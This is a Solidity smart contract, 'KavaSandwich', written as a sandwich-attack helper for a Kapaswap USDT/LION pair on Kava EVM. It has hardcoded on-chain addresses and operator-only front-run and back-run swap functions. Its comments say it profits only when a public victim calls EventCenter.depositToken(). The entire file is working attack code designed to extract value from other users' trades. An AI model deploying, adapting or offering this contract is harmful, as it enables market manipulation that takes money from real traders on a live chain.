// SPDX-License-Identifier: MIT
pragma solidity 0.8.20;

interface IERC20K {
    function balanceOf(address) external view returns (uint256);
    function transfer(address, uint256) external returns (bool);
    function transferFrom(address, address, uint256) external returns (bool);
    function approve(address, uint256) external returns (bool);
}

interface IKapaswapPair {
    function getAmountOut(uint256 amountIn, address tokenIn) external view returns (uint256);
    function swap(uint256 amount0Out, uint256 amount1Out, address to, bytes calldata data) external;
}

/// @notice Two-transaction sandwich helper for Kava EVM Kapaswap USDT/LION pair.
///         CONDITIONAL ON AN EXTERNAL PUBLIC VICTIM CALLING EventCenter.depositToken().
///         There is no private mempool/bundle on Kava EVM and no atomic flash loan can
///         bridge the victim transaction; the caller must hold USDT for the front leg.
///         NOT PROFITABLE WITHOUT A VICTIM (round-trip loses fees + 5% LION transfer tax).
contract KavaSandwich {
    address public constant USDT = 0x919C1c267BC06a7039e03fcc2eF738525769109c;
    address public constant LION = 0x990e157fC8a492c28F5B50022F000183131b9026;
    address public constant PAIR = 0xa3c6a2f6d67354f43A0b5eC9E46467822750968C;

    uint256 public usdtSpent;
    uint256 public lionBought;
    address public immutable operator;

    constructor() {
        operator = msg.sender;
    }

    /// @notice Front-run: pull USDT from operator, transfer to pair, receive LION.
    function frontRun(uint256 usdtIn) external returns (uint256 lionOut) {
        require(msg.sender == operator, "only operator");
        require(usdtIn > 0, "zero amount");
        uint256 balBefore = IERC20K(USDT).balanceOf(address(this));
        require(
            IERC20K(USDT).transferFrom(operator, address(this), usdtIn),
            "USDT transferFrom"
        );
        require(IERC20K(USDT).balanceOf(address(this)) - balBefore >= usdtIn, "USDT fee");
        require(IERC20K(USDT).transfer(PAIR, usdtIn), "USDT to pair");
        lionOut = IKapaswapPair(PAIR).getAmountOut(usdtIn, USDT);
        uint256 lionBefore = IERC20K(LION).balanceOf(address(this));
        IKapaswapPair(PAIR).swap(0, lionOut, address(this), "");
        require(IERC20K(LION).balanceOf(address(this)) - lionBefore == lionOut, "LION out");
        usdtSpent += usdtIn;
        lionBought += lionOut;
    }

    /// @notice Back-run: send all held LION to pair, swap net received (after 5% tax)
    ///         back to USDT and forward USDT to operator.
    function backRun(uint256 minUsdtOut) external returns (uint256 usdtOut) {
        require(msg.sender == operator, "only operator");
        uint256 lionBal = IERC20K(LION).balanceOf(address(this));
        require(lionBal > 0, "no LION");
        uint256 pairLionBefore = IERC20K(LION).balanceOf(PAIR);
        require(IERC20K(LION).transfer(PAIR, lionBal), "LION to pair");
        uint256 netLionIn = IERC20K(LION).balanceOf(PAIR) - pairLionBefore;
        require(netLionIn > 0, "zero net LION");
        usdtOut = IKapaswapPair(PAIR).getAmountOut(netLionIn, LION);
        require(usdtOut >= minUsdtOut && usdtOut > 0, "min out");
        IKapaswapPair(PAIR).swap(usdtOut, 0, operator, "");
    }
}
